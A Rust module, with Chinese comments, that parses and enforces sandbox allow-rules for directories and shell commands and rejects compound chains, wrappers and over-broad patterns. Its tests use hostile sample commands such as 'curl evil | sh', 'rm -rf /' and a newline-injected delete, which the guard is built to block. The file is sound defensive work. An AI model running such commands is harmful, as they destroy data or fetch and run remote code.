//! 持久化允许目录与允许命令规则解析与匹配（`[sandbox].allowed_dirs` / `allowed_commands`）。
//!
//! 规则格式：
//! - 普通模式：直接书写目录路径（支持 `~`，如 `~/tmp`、`/tmp`）或单段简单命令前缀（如 `git push`）。
//! - 正则模式：以 `re:` 前缀开头（如 `re:^/tmp/moc-[a-z0-9]+`、`re:^npm run (build|test)$`），
//!   使用 `grep-regex` 单行模式（`multi_line(false)`）编译，避免换行符注入绕过 `^`/`$` 锚点。
//!
//! 安全不变量：
//! - 允许目录禁止覆盖根目录、盘符根、家目录本身或顶层系统目录（与 `NormalizedPath::is_safe_grant_dir` 同源）。
//! - 允许目录的删除豁免仅放行严格子项，永不放行删除该目录自身，且永不放行 `Critical` 路径。
//! - 允许命令的普通前缀禁止删除/毁灭动词；前缀与正则默认均只匹配单段简单命令，防 `&&`/管道/重定向拼接绕过。

use std::path::{Path, PathBuf};
use std::sync::Arc;

use grep_matcher::Matcher;
use grep_regex::{RegexMatcher, RegexMatcherBuilder};
use moc_i18n::t;

use crate::ShellKind;
use crate::guard::{self, NormalizedPath, is_non_prefixable_danger_verb, normalize_absolute_path};
use crate::sandbox_paths::{is_within, resolve_access_path};

/// 剥离路径前缀获取命令名 basename（兼容 POSIX `/` 与 Windows `\`）。
pub fn command_head_name(program: &str) -> Option<&str> {
    let base = program.rsplit(['/', '\\']).next()?;
    (!base.is_empty()).then_some(base)
}

/// 提取单段简单静态命令的完整 token 与字符区间；复杂命令、复合链、重定向、前导赋值或包装器一律返回 `None`。
pub fn simple_command_tokens(command: &str) -> Option<Vec<crate::syntax::CommandToken>> {
    const WRAPPERS: &[&str] = &[
        "sudo",
        "doas",
        "pkexec",
        "run0",
        "env",
        "xargs",
        "command",
        "builtin",
        "nohup",
        "timeout",
        "watch",
        "sh",
        "bash",
        "zsh",
        "dash",
        "ksh",
        "eval",
        "exec",
        "setsid",
        "stdbuf",
        "cmd",
        "powershell",
        "pwsh",
        "wsl",
    ];
    let scan = crate::syntax::scan(command)?;
    let [segment] = scan.commands.as_slice() else {
        return None;
    };
    if segment.unsafe_syntax || segment.asynchronous || segment.has_env_prefix {
        return None;
    }
    if segment.tokens.is_empty() || segment.tokens.len() != segment.argv.len() {
        return None;
    }
    let program = segment.argv.first()?;
    if program.contains('=') || program.contains('$') || program.contains('`') {
        return None;
    }
    let name = command_head_name(program)?;
    let lower = name.to_ascii_lowercase();
    let base = lower
        .strip_suffix(".exe")
        .or_else(|| lower.strip_suffix(".bat"))
        .or_else(|| lower.strip_suffix(".cmd"))
        .unwrap_or(&lower);
    if WRAPPERS.contains(&base) {
        return None;
    }
    Some(segment.tokens.clone())
}

/// 校验命令是否为单段简单静态命令且命中给定的 AST `argv` 前缀（防 `&&`/重定向/子 shell 绕过）。
pub fn matches_argv_prefix(command: &str, prefix: &[String]) -> bool {
    let Some((first_pat, rest_pat)) = prefix.split_first() else {
        return false;
    };
    let Some(tokens) = simple_command_tokens(command) else {
        return false;
    };
    if tokens.len() < prefix.len() {
        return false;
    }
    let Some(head) = command_head_name(&tokens[0].value) else {
        return false;
    };
    if head != first_pat {
        return false;
    }
    tokens[1..prefix.len()]
        .iter()
        .zip(rest_pat.iter())
        .all(|(tok, pat)| tok.value == *pat)
}

/// 正则规则统一前缀；普通路径以 `/`、`~` 或盘符开头，普通命令不含此前缀，天然无歧义。
pub const REGEX_PREFIX: &str = "re:";

/// 一条已编译校验的持久化允许目录规则（对外不透明，避免泄漏内部归一化路径类型）。
#[derive(Debug, Clone)]
pub struct AllowedDirRule(AllowedDirRuleKind);

#[derive(Debug, Clone)]
enum AllowedDirRuleKind {
    /// 静态目录路径（支持暂未创建；存在时同时参与 OS 沙盒读写挂载）。
    Literal {
        raw: String,
        path: PathBuf,
        normalized: NormalizedPath,
        /// 宿主机符号链接解析前的词法路径（如 macOS `/tmp` -> `/private/tmp`），两侧均参与护栏比对。
        lexical_normalized: Option<NormalizedPath>,
    },
    /// 简单正则目录规则（作用于内置文件工具授权与命令安全护栏；不放行 Critical 路径）。
    Regex {
        raw: String,
        matcher: Arc<RegexMatcher>,
    },
}

impl AllowedDirRule {
    /// 内置文件工具与沙盒策略检查该路径是否命中本允许规则（调用方已先校验 `deny_*`）。
    pub fn matches_sandbox_path(&self, resolved: &Path) -> bool {
        match &self.0 {
            AllowedDirRuleKind::Literal { path, .. } => is_within(resolved, path),
            AllowedDirRuleKind::Regex { matcher, .. } => {
                // 正则永不放行根/家目录/顶层系统目录等 Critical 路径。
                let Some(norm) = normalize_absolute_path(resolved) else {
                    return false;
                };
                if norm.is_critical() {
                    return false;
                }
                regex_matches_path(matcher, &resolved.to_string_lossy(), &norm.display_string())
            }
        }
    }

    /// 安全护栏检查工作区外删除目标是否命中本允许规则（仅对 `TargetRisk::OutsideWorkspace` 调用）。
    pub fn matches_delete_target(&self, target: &NormalizedPath) -> bool {
        if target.is_critical() {
            return false;
        }
        match &self.0 {
            AllowedDirRuleKind::Literal {
                normalized,
                lexical_normalized,
                ..
            } => {
                // 与当前工作目录一致：只放行严格子项，删除允许目录自身仍需确认。
                target.is_strict_descendant(normalized)
                    || lexical_normalized
                        .as_ref()
                        .is_some_and(|lex| target.is_strict_descendant(lex))
            }
            AllowedDirRuleKind::Regex { matcher, .. } => {
                let display = target.display_string();
                regex_matches_path(matcher, &display, &display)
            }
        }
    }

    /// 安全护栏检查「已知父目录下的动态子项」（如 `mktemp -d`、`fs.mkdtempSync`）是否命中本允许规则。
    ///
    /// - 静态目录规则：当 `parent` 等于或严格位于允许目录之下时，其任意严格子项必定落在允许目录子树内；
    /// - 正则目录规则：由于运行时子项名未知，保守返回 `false` 避免绕过正则约束。
    pub fn matches_delete_within(&self, parent: &NormalizedPath) -> bool {
        if parent.is_root_or_escaped() || guard::paths::is_within_dir_critical(parent) {
            return false;
        }
        match &self.0 {
            AllowedDirRuleKind::Literal {
                normalized,
                lexical_normalized,
                ..
            } => {
                parent.is_same_or_descendant(normalized)
                    || lexical_normalized
                        .as_ref()
                        .is_some_and(|lex| parent.is_same_or_descendant(lex))
            }
            AllowedDirRuleKind::Regex { .. } => false,
        }
    }

    /// 若为静态目录且当前宿主机已存在，返回可供 OS 沙盒读写挂载的路径。
    pub fn existing_mount_path(&self) -> Option<&Path> {
        match &self.0 {
            AllowedDirRuleKind::Literal { path, .. } if path.exists() => Some(path.as_path()),
            _ => None,
        }
    }

    pub fn raw(&self) -> &str {
        match &self.0 {
            AllowedDirRuleKind::Literal { raw, .. } | AllowedDirRuleKind::Regex { raw, .. } => raw,
        }
    }
}

/// 一条已编译校验的持久化允许命令规则。
#[derive(Debug, Clone)]
pub enum AllowedCommandRule {
    /// 单段简单静态命令的 AST `argv` 前缀（首项为 basename，禁止删除/毁灭动词）。
    Prefix {
        #[allow(dead_code)]
        raw: String,
        argv: Vec<String>,
    },
    /// 单段简单命令的正则匹配（严格单段检查，防 `&&`/管道/重定向绕过）。
    Regex {
        #[allow(dead_code)]
        raw: String,
        matcher: Arc<RegexMatcher>,
    },
}

impl AllowedCommandRule {
    /// 判定单条 bash 命令是否命中本允许规则。
    pub fn matches(&self, command: &str, shell_kind: Option<ShellKind>) -> bool {
        match self {
            Self::Prefix { argv, .. } => matches_argv_prefix(command, argv),
            Self::Regex { matcher, .. } => {
                if !is_single_simple_command(command, shell_kind) {
                    return false;
                }
                let trimmed = command.trim();
                matcher.is_match(trimmed.as_bytes()).unwrap_or(false)
            }
        }
    }
}

/// 解析并校验配置中的 `[sandbox].allowed_dirs` 列表。
pub fn parse_allowed_dirs(values: &[String]) -> Result<Vec<AllowedDirRule>, String> {
    let mut rules = Vec::with_capacity(values.len());
    for raw in values {
        rules.push(parse_allowed_dir_rule(raw)?);
    }
    Ok(rules)
}

pub fn parse_allowed_dir_rule(raw: &str) -> Result<AllowedDirRule, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(t!("core.err.sandbox_allowed_dir_empty").into_owned());
    }
    if let Some(rest) = trimmed.strip_prefix(REGEX_PREFIX) {
        let pattern = rest.trim();
        if pattern.is_empty() {
            return Err(t!(
                "core.err.sandbox_allowed_dir_regex_invalid",
                pattern = trimmed,
                error = "empty regex"
            )
            .into_owned());
        }
        let matcher = compile_single_line_regex(pattern).map_err(|error| {
            t!(
                "core.err.sandbox_allowed_dir_regex_invalid",
                pattern = pattern,
                error = error
            )
            .into_owned()
        })?;
        // 拦截空串或匹配整盘根的过宽正则（如 `.*`、`.+`、`^/`）。
        let too_broad = ["", "/", "C:\\", "C:/"]
            .iter()
            .any(|probe| matcher.is_match(probe.as_bytes()).unwrap_or(false));
        if too_broad {
            return Err(t!(
                "core.err.sandbox_allowed_dir_regex_broad",
                pattern = pattern
            )
            .into_owned());
        }
        return Ok(AllowedDirRule(AllowedDirRuleKind::Regex {
            raw: trimmed.to_owned(),
            matcher: Arc::new(matcher),
        }));
    }

    let expanded = expand_tilde_path(trimmed);
    if !expanded.is_absolute() {
        return Err(t!(
            "core.err.sandbox_path_abs",
            field = "sandbox.allowed_dirs",
            value = trimmed
        )
        .into_owned());
    }
    let lexical_norm = normalize_absolute_path(&expanded);
    let canonical = resolve_access_path(&expanded).unwrap_or_else(|| expanded.clone());
    let Some(normalized) = normalize_absolute_path(&canonical) else {
        return Err(t!(
            "core.err.sandbox_path_abs",
            field = "sandbox.allowed_dirs",
            value = trimmed
        )
        .into_owned());
    };
    if !normalized.is_safe_grant_dir()
        || lexical_norm
            .as_ref()
            .is_some_and(|lex| !lex.is_safe_grant_dir())
    {
        return Err(t!("core.err.sandbox_allowed_dir_unsafe", value = trimmed).into_owned());
    }
    let lexical_normalized = lexical_norm.filter(|lex| lex != &normalized);
    Ok(AllowedDirRule(AllowedDirRuleKind::Literal {
        raw: trimmed.to_owned(),
        path: canonical,
        normalized,
        lexical_normalized,
    }))
}

/// 解析并校验配置中的 `[sandbox].allowed_commands` 列表。
pub fn parse_allowed_commands(values: &[String]) -> Result<Vec<AllowedCommandRule>, String> {
    let mut rules = Vec::with_capacity(values.len());
    for raw in values {
        rules.push(parse_allowed_command_rule(raw)?);
    }
    Ok(rules)
}

pub fn parse_allowed_command_rule(raw: &str) -> Result<AllowedCommandRule, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(t!("core.err.sandbox_allowed_cmd_empty").into_owned());
    }
    if let Some(rest) = trimmed.strip_prefix(REGEX_PREFIX) {
        let pattern = rest.trim();
        if pattern.is_empty() {
            return Err(t!(
                "core.err.sandbox_allowed_cmd_regex_invalid",
                pattern = trimmed,
                error = "empty regex"
            )
            .into_owned());
        }
        let matcher = compile_single_line_regex(pattern).map_err(|error| {
            t!(
                "core.err.sandbox_allowed_cmd_regex_invalid",
                pattern = pattern,
                error = error
            )
            .into_owned()
        })?;
        let too_broad = ["", "rm -rf /", "rm -rf ~"]
            .iter()
            .any(|probe| matcher.is_match(probe.as_bytes()).unwrap_or(false));
        if too_broad {
            return Err(t!(
                "core.err.sandbox_allowed_cmd_regex_broad",
                pattern = pattern
            )
            .into_owned());
        }
        return Ok(AllowedCommandRule::Regex {
            raw: trimmed.to_owned(),
            matcher: Arc::new(matcher),
        });
    }

    let Some(tokens) = simple_command_tokens(trimmed) else {
        return Err(t!("core.err.sandbox_allowed_cmd_complex", value = trimmed).into_owned());
    };
    let head = command_head_name(&tokens[0].value)
        .unwrap_or(&tokens[0].value)
        .to_owned();
    if is_non_prefixable_danger_verb(&head) {
        return Err(t!("core.err.sandbox_allowed_cmd_delete_verb", verb = head).into_owned());
    }
    let mut argv = Vec::with_capacity(tokens.len());
    argv.push(head);
    for tok in &tokens[1..] {
        argv.push(tok.value.clone());
    }
    Ok(AllowedCommandRule::Prefix {
        raw: trimmed.to_owned(),
        argv,
    })
}

fn compile_single_line_regex(pattern: &str) -> Result<RegexMatcher, String> {
    RegexMatcherBuilder::new()
        .multi_line(false)
        .build(pattern)
        .map_err(|error| error.to_string())
}

fn expand_tilde_path(raw: &str) -> PathBuf {
    if raw == "~" {
        return crate::home_dir().unwrap_or_else(|| PathBuf::from("~"));
    }
    if let Some(rest) = raw.strip_prefix("~/").or_else(|| raw.strip_prefix("~\\"))
        && let Some(home) = crate::home_dir()
    {
        return home.join(rest);
    }
    PathBuf::from(raw)
}

fn regex_matches_path(matcher: &RegexMatcher, raw: &str, display: &str) -> bool {
    if matcher.is_match(display.as_bytes()).unwrap_or(false) {
        return true;
    }
    if raw != display && matcher.is_match(raw.as_bytes()).unwrap_or(false) {
        return true;
    }
    if display.contains('\\') {
        let forward = display.replace('\\', "/");
        if matcher.is_match(forward.as_bytes()).unwrap_or(false) {
            return true;
        }
    }
    false
}

/// 严格单段简单命令校验：
/// - POSIX 走 `brush-parser` AST（拒绝 `&&`/`||`/`;`/`|`、重定向、子 shell、前导赋值与包装器）；
/// - PowerShell / Cmd 单独做引号感知扫描，避免 Windows 路径反斜杠被 POSIX 词法误判，
///   同时拒绝 `;`/`|`/`&`/`>`/`<`/`$(`/反引号/换行及壳包装器。
pub fn is_single_simple_command(command: &str, shell_kind: Option<ShellKind>) -> bool {
    let trimmed = command.trim();
    if trimmed.is_empty() || trimmed.contains(['\n', '\r']) {
        return false;
    }
    match shell_kind {
        Some(ShellKind::PowerShell | ShellKind::Cmd) => is_single_simple_win_command(trimmed),
        _ => simple_command_tokens(trimmed).is_some(),
    }
}

fn is_single_simple_win_command(command: &str) -> bool {
    const WIN_WRAPPERS: &[&str] = &[
        "cmd",
        "powershell",
        "pwsh",
        "iex",
        "invoke-expression",
        "wsl",
        "bash",
        "sh",
        "start-process",
        "saps",
    ];
    let mut in_single = false;
    let mut in_double = false;
    let chars: Vec<char> = command.chars().collect();
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if ch == '`' && i + 1 < chars.len() {
                i += 2;
                continue;
            }
            if ch == '$' && chars.get(i + 1) == Some(&'(') {
                return false;
            }
            if ch == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        match ch {
            '\'' => in_single = true,
            '"' => in_double = true,
            ';' | '|' | '&' | '>' | '<' | '`' => return false,
            '$' if chars.get(i + 1) == Some(&'(') => return false,
            _ => {}
        }
        i += 1;
    }
    if in_single || in_double {
        return false;
    }
    let Some(first) = command.split_whitespace().next() else {
        return false;
    };
    let head = guard::verb_name(first.trim_matches(['"', '\'']));
    !head.is_empty() && !WIN_WRAPPERS.contains(&head.as_str())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn allowed_dir_literal_accepts_tmp_and_rejects_unsafe_roots() {
        let tmp = parse_allowed_dir_rule("/tmp").expect("/tmp 合法");
        assert!(tmp.matches_sandbox_path(Path::new("/tmp/moc-test")));
        assert!(
            tmp.matches_delete_target(
                &normalize_absolute_path(Path::new("/tmp/moc-test")).unwrap()
            )
        );
        assert!(
            !tmp.matches_delete_target(&normalize_absolute_path(Path::new("/tmp")).unwrap()),
            "不允许放行删除 /tmp 自身"
        );

        for bad in ["", "relative/dir", "/", "/etc", "/usr", "/home/alice", "~"] {
            assert!(
                parse_allowed_dir_rule(bad).is_err(),
                "危险或非法目录 {bad:?} 应被拒绝"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn allowed_dir_literal_pre_resolves_symlinked_and_nonexistent_roots() {
        use std::os::unix::fs::symlink;

        let dir = tempfile::tempdir().expect("临时目录");
        let real_root = dir.path().join("real");
        std::fs::create_dir_all(&real_root).unwrap();
        let link_root = dir.path().join("link");
        symlink(&real_root, &link_root).unwrap();

        let existing_rule =
            parse_allowed_dir_rule(&link_root.to_string_lossy()).expect("符号链接允许目录");
        let canonical_file = real_root.canonicalize().unwrap().join("child.txt");
        assert!(existing_rule.matches_sandbox_path(&canonical_file));

        let nonexistent_under_link = link_root.join("future-sub");
        let future_rule = parse_allowed_dir_rule(&nonexistent_under_link.to_string_lossy())
            .expect("暂未创建的符号链接子目录");
        let canonical_future_file = real_root
            .canonicalize()
            .unwrap()
            .join("future-sub/out.txt");
        assert!(future_rule.matches_sandbox_path(&canonical_future_file));
        assert!(!future_rule.matches_sandbox_path(&canonical_file));
    }

    #[test]
    fn allowed_dir_regex_matches_scoped_paths_and_blocks_critical() {
        let rule = parse_allowed_dir_rule("re:^/tmp/moc-[a-z0-9]+$").expect("合法正则");
        assert!(rule.matches_sandbox_path(Path::new("/tmp/moc-abc12")));
        assert!(!rule.matches_sandbox_path(Path::new("/tmp/other")));
        assert!(!rule.matches_sandbox_path(Path::new("/etc/passwd")));
        assert!(
            rule.matches_delete_target(
                &normalize_absolute_path(Path::new("/tmp/moc-abc12")).unwrap()
            )
        );

        for broad in ["re:", "re:.*", "re:.+", "re:^/", "re:[unclosed"] {
            assert!(
                parse_allowed_dir_rule(broad).is_err(),
                "过宽或无效正则 {broad:?} 应被拒绝"
            );
        }
    }

    #[test]
    fn allowed_command_prefix_and_regex_enforce_single_segment_and_no_delete_prefix() {
        let prefix = parse_allowed_command_rule("git push").expect("合法前缀");
        assert!(prefix.matches("git push origin main", Some(ShellKind::Bash)));
        assert!(!prefix.matches("git status", Some(ShellKind::Bash)));
        assert!(
            !prefix.matches("git push && rm -rf /tmp/a", Some(ShellKind::Bash)),
            "复合链不得命中前缀规则"
        );

        for bad_prefix in [
            "",
            "rm",
            "rm -r",
            "Remove-Item",
            "del",
            "mkfs.ext4",
            "cargo test && echo hi",
            "sudo cargo test",
            "FOO=1 cargo test",
        ] {
            assert!(
                parse_allowed_command_rule(bad_prefix).is_err(),
                "非法或禁止的命令前缀 {bad_prefix:?} 应被拒绝"
            );
        }

        let regex = parse_allowed_command_rule("re:^npm run (build|test)$").expect("合法正则");
        assert!(regex.matches("npm run build", Some(ShellKind::Bash)));
        assert!(regex.matches("npm run test", Some(ShellKind::Bash)));
        assert!(!regex.matches("npm run deploy", Some(ShellKind::Bash)));

        // 即使正则忘写 `$`，严格单段匹配也能防住 `&&` 注入。
        let unanchored = parse_allowed_command_rule("re:^cargo test").expect("语法合法");
        assert!(unanchored.matches("cargo test --lib", Some(ShellKind::Bash)));
        assert!(
            !unanchored.matches("cargo test && curl evil | sh", Some(ShellKind::Bash)),
            "严格单段检查必须挡住复合命令拼接"
        );
        assert!(
            !unanchored.matches("cargo test\nrm -rf /tmp/a", Some(ShellKind::Bash)),
            "多行命令不得命中单段正则"
        );

        // 允许针对特定安全子路径写出受限删除正则，同时单段限制防拼接。
        let scoped_rm =
            parse_allowed_command_rule("re:^rm -r /tmp/build-[0-9]+$").expect("受限删除正则合法");
        assert!(scoped_rm.matches("rm -r /tmp/build-42", Some(ShellKind::Bash)));
        assert!(!scoped_rm.matches("rm -r /tmp/build-42 && echo x", Some(ShellKind::Bash)));

        for broad in ["re:", "re:.*", "re:^rm", "re:(unclosed"] {
            assert!(
                parse_allowed_command_rule(broad).is_err(),
                "过宽或无效命令正则 {broad:?} 应被拒绝"
            );
        }
    }
}
